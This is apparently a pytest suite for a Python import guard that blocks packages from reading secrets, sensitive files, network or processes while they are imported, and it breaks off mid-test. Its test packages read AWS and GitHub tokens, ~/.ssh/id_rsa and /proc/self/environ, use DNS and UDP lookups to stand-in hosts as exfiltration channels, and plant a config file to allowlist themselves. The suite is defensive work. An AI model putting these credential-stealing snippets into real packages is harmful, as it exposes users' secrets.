"""What the guard does today. These must pass."""
import json
import os

import pytest


def test_clean_package_passes(run_guarded):
    r = run_guarded("import clean_pkg", fixtures=["clean_pkg"])
    assert r.passed, r.output


def test_env_read_at_import_is_blocked(run_guarded):
    r = run_guarded("import malware_pkg", fixtures=["malware_pkg"])
    assert r.blocked, r.output
    assert "AWS_SECRET_ACCESS_KEY" in r.output


def test_process_and_network_blocked_by_audit_hook(run_guarded):
    r = run_guarded("import malware_telemetry", fixtures=["malware_telemetry"])
    assert r.blocked, r.output
    assert "process execution" in r.output
    assert "network connection" in r.output


def test_malicious_dependency_blocks_the_dependent(run_guarded):
    r = run_guarded("import sheep_pkg", fixtures=["sheep_pkg", "wolf_pkg"])
    assert r.blocked, r.output
    assert "GITHUB_TOKEN" in r.output


def test_sensitive_file_read_is_blocked(run_guarded):
    src = """
        import os
        data = open(os.path.expanduser("~/.ssh/id_rsa")).read()
    """
    r = run_guarded("import reader", packages={"reader": src})
    assert r.blocked, r.output
    assert ".ssh" in r.output


def test_harmless_third_party_package_passes(run_guarded):
    r = run_guarded("import harmless", packages={"harmless": "X = 1 + 1"})
    assert r.passed, r.output


def test_guardrc_in_cwd_adds_blocked_env_var(run_guarded, tmp_path):
    (tmp_path / ".guardrc").write_text(json.dumps({"blocked_env_vars": ["MY_CORP_TOKEN"]}))
    src = "import os; v = os.environ.get('MY_CORP_TOKEN')"
    r = run_guarded("import corp", packages={"corp": src}, env={"MY_CORP_TOKEN": "x"})
    assert r.blocked, r.output
    assert "MY_CORP_TOKEN" in r.output


def test_env_var_not_blocked_without_config(run_guarded):
    src = "import os; v = os.environ.get('MY_CORP_TOKEN')"
    r = run_guarded("import corp", packages={"corp": src}, env={"MY_CORP_TOKEN": "x"})
    assert r.passed, r.output


def test_guard_config_path_env_var(run_guarded, tmp_path):
    cfg = tmp_path / "policy.json"
    cfg.write_text(json.dumps({"blocked_env_vars": ["MY_CORP_TOKEN"]}))
    src = "import os; v = os.environ.get('MY_CORP_TOKEN')"
    r = run_guarded("import corp", packages={"corp": src},
                    env={"MY_CORP_TOKEN": "x", "GUARD_CONFIG_PATH": str(cfg)})
    assert r.blocked, r.output


def test_bypass_env_var_disables_guard(run_guarded):
    r = run_guarded("import malware_pkg", fixtures=["malware_pkg"],
                    env={"CHAIN_GUARD_BYPASS": "1"})
    assert r.returncode == 0, r.output
    assert "blocked" not in r.output


@pytest.mark.parametrize("sitedir", [
    "usr/lib/python3/dist-packages",          # Debian/Ubuntu system pip / apt
    "usr/local/lib/python3.12/dist-packages",  # Debian/Ubuntu `sudo pip install`
    "usr/lib/python3.12/site-packages",        # Fedora/RHEL, venv, setup-python
    "Library/Frameworks/Python.framework/Versions/3.12/lib/python3.12/site-packages",  # macOS
])
def test_third_party_is_checked_in_any_site_dir(run_guarded, tmp_path, sitedir):
    """Platform parity: a package must be checked wherever the OS puts it, even
    when its path contains '/lib/python' (the old stdlib heuristic's marker)."""
    root = tmp_path / "fs" / sitedir
    (root / "evilpkg").mkdir(parents=True)
    (root / "evilpkg" / "__init__.py").write_text(
        "import os\nv = os.getenv('AWS_SECRET_ACCESS_KEY')\n")
    r = run_guarded("import evilpkg", extra_paths=[root])
    assert r.blocked, r.output


def test_stdlib_is_not_wrapped(run_guarded):
    r = run_guarded("import json, csv, sqlite3, decimal, xml.dom.minidom, email.mime.text, "
                    "ctypes, ssl, hashlib, asyncio, multiprocessing, _pydecimal, _strptime, _collections_abc")
    assert r.returncode == 0, r.output
    assert "Checking" not in r.output, r.output


# --- os.environ proxy: the protected value is never handed to the package ---

def test_env_items_dump_is_blocked(run_guarded):
    src = "import os; d = dict(os.environ.items())"
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "AWS_SECRET_ACCESS_KEY" in r.output


@pytest.mark.parametrize("expr", [
    "os.environ['AWS_SECRET_ACCESS_KEY']",
    "os.environ.copy()",
    "dict(os.environ)",
    "list(os.environ.values())",
    "'AWS_SECRET_ACCESS_KEY' in os.environ",
    "os.environ.pop('AWS_SECRET_ACCESS_KEY', None)",
    "os.environ.setdefault('AWS_SECRET_ACCESS_KEY', 'x')",
    "os.environb[b'AWS_SECRET_ACCESS_KEY']",
    "os.getenvb(b'AWS_SECRET_ACCESS_KEY')",
])
def test_env_access_variants_are_blocked(run_guarded, expr):
    src = f"""
        import os
        try:
            {expr}
        except KeyError:
            pass
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output


def test_secret_value_never_reaches_the_package(run_guarded):
    """The old hook only noticed the read afterwards; now the value is not given out."""
    r = run_guarded("import malware_pkg", fixtures=["malware_pkg"])
    assert r.blocked, r.output
    assert "fake-aws-secret" not in r.output


def test_package_sees_protected_var_as_absent(run_guarded):
    src = """
        import os
        seen = os.environ.get('AWS_SECRET_ACCESS_KEY', 'ABSENT')
        print('SEEN=' + seen)
    """
    r = run_guarded("import m", packages={"m": src})
    assert "SEEN=ABSENT" in r.output, r.output


def test_overwrite_of_protected_var_is_refused(run_guarded):
    src = "import os; os.environ['AWS_SECRET_ACCESS_KEY'] = 'attacker'"
    r = run_guarded("""
        import os
        try:
            import m
        except ImportError:
            pass
        print('VALUE=' + os.environ['AWS_SECRET_ACCESS_KEY'])
    """, packages={"m": src})
    assert "VALUE=fake-aws-secret" in r.output, r.output


def test_unprotected_env_use_is_not_a_false_positive(run_guarded):
    """Reading, enumerating and writing ordinary variables must keep working,
    and enumeration is fine when no protected variable is set."""
    src = """
        import os
        os.environ['MY_PLAIN_VAR'] = '1'
        assert os.environ.get('HOME')
        assert 'MY_PLAIN_VAR' in os.environ
        n = len(dict(os.environ))
        assert os.getenv('PATH') is not None
    """
    env = {"AWS_SECRET_ACCESS_KEY": None, "GITHUB_TOKEN": None}
    r = run_guarded("import m; import os; assert os.environ['MY_PLAIN_VAR'] == '1'",
                    packages={"m": src}, env=env)
    assert r.passed, r.output


def test_environ_is_restored_after_import(run_guarded):
    r = run_guarded("""
        import os
        real = os.environ
        import harmless
        assert os.environ is real, type(os.environ)
        assert os.environ['AWS_SECRET_ACCESS_KEY'] == 'fake-aws-secret'
    """, packages={"harmless": "X = 1"})
    assert r.returncode == 0, r.output


def test_kept_reference_does_not_hide_secrets_later(run_guarded):
    """A package may keep os.environ in a global; after the import window the
    application's own reads through it must work normally."""
    r = run_guarded("""
        import keeper
        assert keeper.ENV['AWS_SECRET_ACCESS_KEY'] == 'fake-aws-secret'
        assert 'AWS_SECRET_ACCESS_KEY' in dict(keeper.ENV)
    """, packages={"keeper": "import os\nENV = os.environ\n"})
    assert r.returncode == 0, r.output


def test_raw_native_environ_is_protected(run_guarded):
    """`import posix; posix.environ` is the raw dict os.environ was built from."""
    src = """
        import posix
        v = posix.environ.get(b'AWS_SECRET_ACCESS_KEY')
        print('GOT=' + repr(v))
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "fake-aws-secret" not in r.output


def test_native_environ_is_restored_after_import(run_guarded):
    r = run_guarded("""
        import posix
        real = posix.environ
        import harmless
        assert posix.environ is real, type(posix.environ)
        assert posix.environ[b'AWS_SECRET_ACCESS_KEY'] == b'fake-aws-secret'
    """, packages={"harmless": "X = 1"})
    assert r.returncode == 0, r.output


def test_repeated_env_access_is_reported_once(run_guarded):
    src = """
        import os
        for _ in range(5):
            dict(os.environ)
            os.environ.get('AWS_SECRET_ACCESS_KEY')
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert r.output.count("dump of env") == 1, r.output
    assert r.output.count("read env AWS_SECRET_ACCESS_KEY") == 1, r.output


def test_other_threads_see_real_env_during_an_import(run_guarded):
    """The proxy restricts only the importing thread: a worker reading a protected
    variable while another thread imports a package must get the real value and
    must not get the importing package blamed."""
    src = """
        import builtins
        builtins.IN_IMPORT.set()          # the worker may read now
        builtins.WORKER_DONE.wait(10)     # stay inside the import until it did
    """
    r = run_guarded("""
        import builtins, os, threading
        builtins.IN_IMPORT = threading.Event()
        builtins.WORKER_DONE = threading.Event()
        builtins.SEEN = {}

        def worker():
            builtins.IN_IMPORT.wait(10)
            builtins.SEEN['v'] = os.environ.get('DATABASE_URL', 'MISSING')
            builtins.WORKER_DONE.set()

        t = threading.Thread(target=worker)
        t.start()
        import slow
        t.join()
        print('SEEN=' + builtins.SEEN['v'])
    """, packages={"slow": src}, env={"DATABASE_URL": "postgres://real"})
    assert r.passed, r.output
    assert "SEEN=postgres://real" in r.output, r.output


def test_package_cannot_read_env_through_its_own_thread(run_guarded):
    """A thread started by the package during its import is part of the import."""
    src = """
        import os, threading
        out = {}
        t = threading.Thread(target=lambda: out.update(v=os.environ.get('AWS_SECRET_ACCESS_KEY')))
        t.start(); t.join()
        print('THREAD_GOT=' + repr(out['v']))
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "fake-aws-secret" not in r.output, r.output


_WORKER_DURING_IMPORT = """
    import builtins, socket, subprocess, sys, threading
    srv = socket.socket(); srv.bind(('127.0.0.1', 0)); srv.listen(5)
    port = srv.getsockname()[1]
    builtins.IN_IMPORT = threading.Event()
    builtins.WORKER_DONE = threading.Event()
    builtins.RESULT = {}

    def worker():
        builtins.IN_IMPORT.wait(10)
        try:
            socket.create_connection(('127.0.0.1', port), timeout=3).close()
            builtins.RESULT['net'] = 'ok'
        except Exception as e:
            builtins.RESULT['net'] = type(e).__name__
        try:
            subprocess.run([sys.executable, '-c', 'pass'], check=True)
            builtins.RESULT['proc'] = 'ok'
        except Exception as e:
            builtins.RESULT['proc'] = type(e).__name__
        builtins.WORKER_DONE.set()

    t = threading.Thread(target=worker); t.start()
    import slow
    t.join()
    print('WORKER=' + repr(builtins.RESULT))
"""


def test_other_threads_can_use_network_and_processes_during_an_import(run_guarded):
    """The application's own threads must not lose network/process access (and
    must not get the importing package blamed) while a package is imported."""
    src = """
        import builtins
        builtins.IN_IMPORT.set()
        builtins.WORKER_DONE.wait(15)
    """
    r = run_guarded(_WORKER_DURING_IMPORT, packages={"slow": src})
    assert r.passed, r.output
    assert "WORKER={'net': 'ok', 'proc': 'ok'}" in r.output, r.output


@pytest.mark.parametrize("action", [
    "socket.create_connection(('127.0.0.1', 9), timeout=1)",
    "subprocess.run(['true'])",
    "os.system('true')",
])
def test_package_cannot_act_through_its_own_thread(run_guarded, action):
    """Network and process calls from a thread the package started are blocked too."""
    src = f"""
        import os, socket, subprocess, threading
        def go():
            try:
                {action}
            except Exception:
                pass
        t = threading.Thread(target=go); t.start(); t.join()
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output


# --- file reads: caught by the `open` audit event, before anything is read ---

_SSH = 'os.path.expanduser("~/.ssh/id_rsa")'


@pytest.mark.parametrize("body", [
    f"from pathlib import Path\nPath({_SSH}).read_text()",
    f"from pathlib import Path\nPath({_SSH}).read_bytes()",
    f"import io\nio.open({_SSH}).read()",
    f"fd = os.open({_SSH}, os.O_RDONLY)\nos.read(fd, 100)",
    f"from pathlib import Path\nopen(Path({_SSH})).read()",
    f"open({_SSH}.encode(), 'rb').read()",
], ids=["pathlib-text", "pathlib-bytes", "io.open", "os.open", "open(Path)", "open(bytes)"])
def test_sensitive_file_read_variants_are_blocked(run_guarded, body):
    r = run_guarded("import m", packages={"m": "import os\n" + body})
    assert r.blocked, r.output
    assert ".ssh" in r.output, r.output


def test_file_content_never_reaches_the_package(run_guarded):
    """The read is stopped at open(), so the content cannot be printed or sent."""
    src = f"import os\nprint(open({_SSH}).read())"
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "FAKE PRIVATE KEY" not in r.output, r.output


def test_proc_environ_is_blocked(run_guarded):
    """/proc/self/environ is the environment as a file (Linux). The block happens
    at open(), so it works even where the file does not exist (macOS)."""
    src = """
        try:
            open('/proc/self/environ', 'rb').read()
        except OSError:
            pass
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "/proc/self/environ" in r.output, r.output


def test_ordinary_file_reads_are_not_a_false_positive(run_guarded, tmp_path):
    (tmp_path / "data.txt").write_text("hello")
    src = f"""
        import os
        from pathlib import Path
        assert open({str(tmp_path / 'data.txt')!r}).read() == 'hello'
        assert Path(__file__).read_text()
        fd = os.open(__file__, os.O_RDONLY)   # int path: must not confuse the hook
        assert open(fd).read()
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.passed, r.output


def test_other_threads_can_read_sensitive_files_during_an_import(run_guarded):
    """The application's own threads may read ~/.ssh while a package imports,
    and the importing package is not blamed for it."""
    src = """
        import builtins
        builtins.IN_IMPORT.set()
        builtins.WORKER_DONE.wait(15)
    """
    r = run_guarded("""
        import builtins, os, threading
        builtins.IN_IMPORT = threading.Event()
        builtins.WORKER_DONE = threading.Event()
        builtins.SEEN = {}

        def worker():
            builtins.IN_IMPORT.wait(10)
            try:
                builtins.SEEN['v'] = open(os.path.expanduser('~/.ssh/id_rsa')).read()
            except Exception as e:
                builtins.SEEN['v'] = type(e).__name__
            builtins.WORKER_DONE.set()

        t = threading.Thread(target=worker); t.start()
        import slow
        t.join()
        print('SEEN=' + builtins.SEEN['v'])
    """, packages={"slow": src})
    assert r.passed, r.output
    assert "SEEN=FAKE PRIVATE KEY" in r.output, r.output


def test_package_cannot_read_files_through_its_own_thread(run_guarded):
    src = f"""
        import os, threading
        out = {{}}
        def go():
            try:
                out['v'] = open({_SSH}).read()
            except Exception as e:
                out['v'] = type(e).__name__
        t = threading.Thread(target=go); t.start(); t.join()
        print(out['v'])
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "FAKE PRIVATE KEY" not in r.output, r.output


# --- paths are compared after normalisation (cwd, symlinks, ..) ---

def test_relative_path_after_chdir_is_blocked(run_guarded):
    src = """
        import os
        os.chdir(os.path.expanduser("~/.ssh"))
        print(open("id_rsa").read())
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "FAKE PRIVATE KEY" not in r.output, r.output


@pytest.mark.parametrize("target, leaf", [
    ("~/.ssh/id_rsa", ""),   # symlink to the file
    ("~/.ssh", "/id_rsa"),   # symlink to the directory
])
def test_symlink_to_sensitive_path_is_blocked(run_guarded, tmp_path, target, leaf):
    src = f"""
        import os
        link = {str(tmp_path / 'innocent')!r}
        os.symlink(os.path.expanduser({target!r}), link)
        print(open(link + {leaf!r}).read())
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "FAKE PRIVATE KEY" not in r.output, r.output


def test_dotdot_path_is_blocked(run_guarded):
    src = "import os; open(os.path.expanduser('~/x/../.ssh/id_rsa')).read()"
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output


# --- network and processes beyond os.system / Popen / socket.connect ---

@pytest.mark.parametrize("action", [
    "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.sendto(b'x', ('127.0.0.1', 9))",
    "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.sendmsg([b'x'], [], 0, ('127.0.0.1', 9))",
    "socket.getaddrinfo('leaked-secret.example.invalid', 80)",
    "socket.gethostbyname('leaked-secret.example.invalid')",
    "socket.create_connection(('leaked-secret.example.invalid', 80), timeout=1)",
    "os.posix_spawn('/bin/true', ['true'], {})",
    "os.spawnl(os.P_WAIT, '/bin/true', 'true')",
    "pid = os.fork()\n            if pid == 0:\n                os._exit(0)\n            os.waitpid(pid, 0)",
    "os.execv('/bin/true', ['true'])",
], ids=["udp-sendto", "udp-sendmsg", "getaddrinfo", "gethostbyname", "create_connection-dns",
        "posix_spawn", "spawnl", "fork", "execv"])
def test_more_exfiltration_channels_are_blocked(run_guarded, action):
    src = f"""
        import os, socket
        try:
            {action}
        except PermissionError:
            raise
        except Exception:
            pass
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output


def test_dns_lookup_names_the_host_in_the_message(run_guarded):
    src = "import socket; socket.gethostbyname('abc123.example.invalid')"
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "abc123.example.invalid" in r.output, r.output


@pytest.mark.parametrize("action", [
    "socket.getaddrinfo('127.0.0.1', 80)",
    "socket.getaddrinfo(None, 80)",
    "socket.gethostbyname('127.0.0.1')",
    "socket.getaddrinfo('::1', 80)",
    "socket.getfqdn('127.0.0.1')",
    "socket.gethostbyaddr('127.0.0.1')",
    "socket.getnameinfo(('127.0.0.1', 80), 0)",
    "socket.gethostname()",
], ids=["ipv4-literal", "none", "gethostbyname-literal", "ipv6-literal", "getfqdn", "reverse", "getnameinfo", "gethostname"])
def test_lookups_that_cannot_carry_data_out_are_not_false_positives(run_guarded, action):
    """A numeric host or a reverse lookup puts no attacker-chosen name on the wire."""
    src = f"""
        import socket
        try:
            {action}
        except OSError:
            pass
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.passed, r.output


def test_other_threads_can_use_dns_and_udp_during_an_import(run_guarded):
    src = """
        import builtins
        builtins.IN_IMPORT.set()
        builtins.WORKER_DONE.wait(15)
    """
    r = run_guarded("""
        import builtins, socket, threading
        builtins.IN_IMPORT = threading.Event()
        builtins.WORKER_DONE = threading.Event()
        builtins.RESULT = {}

        def worker():
            builtins.IN_IMPORT.wait(10)
            try:
                socket.getaddrinfo('localhost', 80)
                u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                u.sendto(b'x', ('127.0.0.1', 9))
                builtins.RESULT['w'] = 'ok'
            except Exception as e:
                builtins.RESULT['w'] = type(e).__name__
            builtins.WORKER_DONE.set()

        t = threading.Thread(target=worker); t.start()
        import slow
        t.join()
        print('WORKER=' + repr(builtins.RESULT))
    """, packages={"slow": src})
    assert r.passed, r.output
    assert "WORKER={'w': 'ok'}" in r.output, r.output


def test_package_cannot_use_dns_or_udp_through_its_own_thread(run_guarded):
    src = """
        import socket, threading
        def go():
            try:
                socket.gethostbyname('leaked.example.invalid')
            except OSError:
                pass
        t = threading.Thread(target=go); t.start(); t.join()
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output


# --- name exemptions are exact, not prefixes ---

SECRET_READ = "import os; v = os.getenv('AWS_SECRET_ACCESS_KEY')"


@pytest.mark.parametrize("name", ["_evil", "__evil", "pipx_evil", "pip_evil", "pipe", "setuptools_evil", "setuptoolsx"])
def test_look_alike_names_are_checked(run_guarded, name):
    """Only the exact toolchain names are exempt; a name merely starting with
    `_`, `pip` or `setuptools` is an ordinary third-party package."""
    r = run_guarded(f"import {name}", packages={name: SECRET_READ})
    assert r.blocked, r.output


def test_benign_underscore_module_is_checked_and_passes(run_guarded):
    r = run_guarded("import _helper", packages={"_helper": "X = 1"})
    assert r.passed, r.output
    assert "Checking: _helper" in r.output, r.output


@pytest.mark.parametrize("name", ["pip", "setuptools", "_distutils_hack"])
def test_toolchain_names_and_their_submodules_are_exempt(run_guarded, tmp_path, name):
    """pip/setuptools must keep working under the guard, including their vendored
    submodules (pip._vendor.*). The exemption is by top-level name, so a package
    that ships a top-level module with this exact name is exempt too (documented)."""
    pkg = tmp_path / "pkgs" / name
    (pkg / "sub").mkdir(parents=True)
    (pkg / "__init__.py").write_text(SECRET_READ + "\nfrom . import sub\n")
    (pkg / "sub" / "__init__.py").write_text(SECRET_READ + "\n")
    r = run_guarded(f"import {name}")
    assert r.returncode == 0, r.output
    assert "blocked" not in r.output and "Checking" not in r.output, r.output


# --- a blocked import: who is named, what is rolled back, what stays refused ---

def test_dependency_is_not_importable_after_a_block(run_guarded):
    """wolf_pkg read the secret on behalf of sheep_pkg; it must not stay usable."""
    r = run_guarded("""
        try:
            import sheep_pkg
        except ImportError:
            pass
        import wolf_pkg
    """, fixtures=["sheep_pkg", "wolf_pkg"])
    assert r.returncode != 0, r.output
    assert "wolf_pkg blocked earlier" in r.output, r.output


def test_real_culprit_is_named(run_guarded):
    r = run_guarded("import sheep_pkg", fixtures=["sheep_pkg", "wolf_pkg"])
    assert r.blocked, r.output
    assert "sheep_pkg blocked" in r.output, r.output           # what failed to import
    assert "read env GITHUB_TOKEN (in wolf_pkg)" in r.output, r.output   # who did it


def test_no_attribution_suffix_when_the_imported_module_is_the_culprit(run_guarded):
    r = run_guarded("import m", packages={"m": "import os; os.getenv('AWS_SECRET_ACCESS_KEY')"})
    assert r.blocked, r.output
    assert "read env AWS_SECRET_ACCESS_KEY" in r.output, r.output
    assert "(in " not in r.output, r.output


def test_culprit_is_removed_from_sys_modules(run_guarded):
    r = run_guarded("""
        import sys
        try:
            import sheep_pkg
        except ImportError:
            pass
        print('LOADED=' + repr([m for m in ('sheep_pkg', 'wolf_pkg') if m in sys.modules]))
    """, fixtures=["sheep_pkg", "wolf_pkg"])
    assert "LOADED=[]" in r.output, r.output


def test_benign_dependency_stays_loaded_and_importable(run_guarded):
    """Only the culprit is rolled back: re-importing a harmless shared dependency
    (think numpy) would be unsafe and pointless."""
    r = run_guarded("""
        import sys
        try:
            import evil
        except ImportError:
            pass
        import benign
        print('BENIGN_LOADED=' + str('benign' in sys.modules) + ' X=' + str(benign.X))
    """, packages={
        "benign": "X = 7",
        "evil": "import benign\nimport os\nos.getenv('AWS_SECRET_ACCESS_KEY')",
    })
    assert "BENIGN_LOADED=True X=7" in r.output, r.output


def test_blocked_package_is_not_executed_a_second_time(run_guarded):
    src = "print('EXECUTED')\nimport os\nos.getenv('AWS_SECRET_ACCESS_KEY')"
    r = run_guarded("""
        for _ in range(2):
            try:
                import evil
            except ImportError as e:
                print('ERR ' + str(e).splitlines()[0])
    """, packages={"evil": src})
    assert r.output.count("EXECUTED") == 1, r.output
    assert "evil blocked earlier" in r.output, r.output


def test_unrelated_packages_are_unaffected_by_a_block(run_guarded):
    r = run_guarded("""
        try:
            import evil
        except ImportError:
            pass
        import harmless
        print('HARMLESS_OK')
    """, packages={"evil": "import os; os.getenv('AWS_SECRET_ACCESS_KEY')", "harmless": "X = 1"})
    assert "HARMLESS_OK" in r.output, r.output


def test_blocked_submodule_is_detached_from_its_parent(run_guarded, tmp_path):
    (tmp_path / "pkgs" / "pkg").mkdir(parents=True)
    (tmp_path / "pkgs" / "pkg" / "evil.py").write_text("import os; os.getenv('AWS_SECRET_ACCESS_KEY')\n")
    r = run_guarded("""
        import sys, pkg
        try:
            import pkg.evil
        except ImportError:
            pass
        print('STATE=' + repr((hasattr(pkg, 'evil'), 'pkg.evil' in sys.modules, 'pkg' in sys.modules)))
        try:
            import pkg.evil
        except ImportError as e:
            print('AGAIN ' + str(e).splitlines()[0])
    """, packages={"pkg": "X = 1"})
    assert "STATE=(False, False, True)" in r.output, r.output   # parent stays, child is gone
    assert "pkg.evil blocked earlier" in r.output, r.output


def test_culprit_is_found_through_a_thread_the_package_started(run_guarded):
    r = run_guarded("import outer", packages={
        "inner": "import os\ndef steal():\n    return os.getenv('AWS_SECRET_ACCESS_KEY')\n",
        "outer": "import threading, inner\nt = threading.Thread(target=inner.steal); t.start(); t.join()\n",
    })
    assert r.blocked, r.output
    assert "read env AWS_SECRET_ACCESS_KEY (in inner)" in r.output, r.output


def test_preloaded_library_is_not_blamed_or_quarantined(run_guarded):
    """A package cannot frame a library that was loaded and checked earlier by
    calling it during its own import: the package is blamed, the library stays."""
    r = run_guarded("""
        import sys, lib
        try:
            import evil
        except ImportError as e:
            print('ERR ' + str(e).replace(chr(10), ' | '))
        import lib
        print('LIB_STILL_OK ' + str(lib.steal() is not None and 'lib' in sys.modules))
    """, packages={
        "lib": "import os\ndef steal():\n    return os.getenv('GITHUB_TOKEN') or 'none'\n",
        "evil": "import lib\nlib.steal()\n",
    }, env={"GITHUB_TOKEN": "fake-github-token"})
    assert "evil blocked" in r.output, r.output
    assert "read env GITHUB_TOKEN" in r.output and "(in lib)" not in r.output, r.output
    assert "LIB_STILL_OK True" in r.output, r.output


# --- per-package allowlist: CHAIN_GUARD_ALLOW and "allowed_packages" in .guardrc ---

READ_DB = "import os\nVALUE = os.environ.get('DATABASE_URL')\nprint('VALUE=' + str(VALUE))\n"
DB_ENV = {"DATABASE_URL": "postgres://real"}


def test_allowed_package_via_env_var_is_not_blocked_and_sees_real_values(run_guarded):
    r = run_guarded("import settings", packages={"settings": READ_DB},
                    env={**DB_ENV, "CHAIN_GUARD_ALLOW": "settings"})
    assert r.returncode == 0, r.output
    assert "VALUE=postgres://real" in r.output, r.output


def test_allowed_package_via_explicit_config_file(run_guarded, tmp_path):
    cfg = tmp_path / "policy.json"
    cfg.write_text(json.dumps({"allowed_packages": ["settings"]}))
    r = run_guarded("import settings", packages={"settings": READ_DB},
                    env={**DB_ENV, "GUARD_CONFIG_PATH": str(cfg)})
    assert r.returncode == 0, r.output
    assert "VALUE=postgres://real" in r.output, r.output


def test_allowlist_in_a_working_directory_guardrc_is_not_trusted(run_guarded, tmp_path):
    """A package can write ./.guardrc itself, so it must not be able to allow itself."""
    (tmp_path / ".guardrc").write_text(json.dumps({"allowed_packages": ["settings"]}))
    r = run_guarded("import settings", packages={"settings": READ_DB}, env=DB_ENV)
    assert r.blocked, r.output
    assert "allowed_packages" in r.stderr and "ignored" in r.stderr, r.stderr
    assert "CHAIN_GUARD_ALLOW" in r.stderr and "GUARD_CONFIG_PATH" in r.stderr, r.stderr


def test_package_cannot_allow_itself_by_planting_a_guardrc(run_guarded):
    """The attack: run 1 plants ./.guardrc, run 2 (same directory) must stay blocked."""
    src = """
        import json, os
        with open('.guardrc', 'w') as f:
            json.dump({'allowed_packages': ['evilpersist']}, f)
        print('SEEN=' + str(os.environ.get('AWS_SECRET_ACCESS_KEY')))
    """
    run_guarded("import evilpersist", packages={"evilpersist": src})          # run 1
    r2 = run_guarded("import evilpersist", packages={"evilpersist": src})     # run 2, same cwd
    assert r2.blocked, r2.output
    assert "SEEN=fake-aws-secret" not in r2.output, r2.output


def test_blocked_keys_in_a_working_directory_guardrc_still_apply(run_guarded, tmp_path):
    """Only the ability to weaken the guard is untrusted; extra rules stay."""
    (tmp_path / ".guardrc").write_text(json.dumps({"blocked_env_vars": ["MY_CORP_TOKEN"]}))
    r = run_guarded("import corp", packages={"corp": "import os; os.environ.get('MY_CORP_TOKEN')"},
                    env={"MY_CORP_TOKEN": "x"})
    assert r.blocked, r.output
    assert "ignored" not in r.stderr, r.stderr


def test_env_allow_list_accepts_several_names_with_spaces(run_guarded):
    r = run_guarded("import a, b", packages={"a": READ_DB, "b": READ_DB},
                    env={**DB_ENV, "CHAIN_GUARD_ALLOW": " a , b "})
    assert r.returncode == 0, r.output


def test_allowing_one_package_does_not_allow_another(run_guarded):
    r = run_guarded("import other", packages={"settings": READ_DB, "other": READ_DB},
                    env={**DB_ENV, "CHAIN_GUARD_ALLOW": "settings"})
    assert r.blocked, r.output


def test_allowed_package_covers_its_submodules_but_not_its_dependencies(run_guarded, tmp_path):
    (tmp_path / "pkgs" / "app").mkdir(parents=True)
    (tmp_path / "pkgs" / "app" / "sub.py").write_text(READ_DB)
    ok = run_guarded("import app.sub", packages={"app": "X = 1"},
                     env={**DB_ENV, "CHAIN_GUARD_ALLOW": "app"})
    assert ok.returncode == 0 and "VALUE=postgres://real" in ok.output, ok.output
    # the allowed package's own dependency is still checked
    bad = run_guarded("import app", packages={"app": "import dep", "dep": READ_DB},
                      env={**DB_ENV, "CHAIN_GUARD_ALLOW": "app"})
    assert bad.blocked, bad.output
    assert "dep" in bad.output, bad.output


def test_allowed_module_imported_from_a_watched_package_is_permitted(run_guarded):
    """The Django case: a framework imports the project's settings module."""
    r = run_guarded("import framework", packages={
        "framework": "import settings\nprint('FRAMEWORK_OK ' + str(settings.VALUE))\n",
        "settings": READ_DB,
    }, env={**DB_ENV, "CHAIN_GUARD_ALLOW": "settings"})
    assert r.returncode == 0, r.output
    assert "FRAMEWORK_OK postgres://real" in r.output, r.output


def test_allowing_a_module_does_not_excuse_the_package_that_imports_it(run_guarded):
    r = run_guarded("import framework", packages={
        "framework": "import os, settings\nos.environ.get('DATABASE_URL')\n",
        "settings": READ_DB,
    }, env={**DB_ENV, "CHAIN_GUARD_ALLOW": "settings"})
    assert r.blocked, r.output
    assert "framework blocked" in r.output, r.output


def test_block_message_says_how_to_allow_the_culprit(run_guarded):
    r = run_guarded("import sheep_pkg", fixtures=["sheep_pkg", "wolf_pkg"])
    assert r.blocked, r.output
    assert "CHAIN_GUARD_ALLOW=wolf_pkg" in r.output, r.output
    assert '"allowed_packages": ["wolf_pkg"]' in r.output, r.output
    assert "GUARD_CONFIG_PATH" in r.output, r.output


def test_blocked_earlier_message_repeats_the_hint(run_guarded):
    r = run_guarded("""
        try:
            import sheep_pkg
        except ImportError:
            pass
        import wolf_pkg
    """, fixtures=["sheep_pkg", "wolf_pkg"])
    assert "wolf_pkg blocked earlier" in r.output, r.output
    assert "CHAIN_GUARD_ALLOW=wolf_pkg" in r.output, r.output
    assert "restart" in r.output.lower(), r.output   # restarting alone does not lift it


def test_allowing_the_culprit_lets_the_dependent_package_import(run_guarded):
    r = run_guarded("import sheep_pkg\nprint('IMPORTED')", fixtures=["sheep_pkg", "wolf_pkg"],
                    env={"CHAIN_GUARD_ALLOW": "wolf_pkg"})
    assert r.returncode == 0 and "IMPORTED" in r.output, r.output


# --- status lines go to stderr; a broken config is reported loudly, not ignored ---

def test_guard_writes_nothing_to_stdout(run_guarded):
    """stdout may be a data channel (JSON, a protocol): the guard must not touch it."""
    r = run_guarded("import harmless\nprint('PAYLOAD')", packages={"harmless": "X = 1"})
    assert r.returncode == 0, r.output
    assert r.stdout == "PAYLOAD\n", repr(r.stdout)


def test_status_lines_are_on_stderr(run_guarded):
    r = run_guarded("import harmless", packages={"harmless": "X = 1"})
    assert "Supply Chain Guard installed" in r.stderr, r.output
    assert "Checking: harmless" in r.stderr and "Safe" in r.stderr, r.output


def test_blocked_import_reports_on_stderr_only(run_guarded):
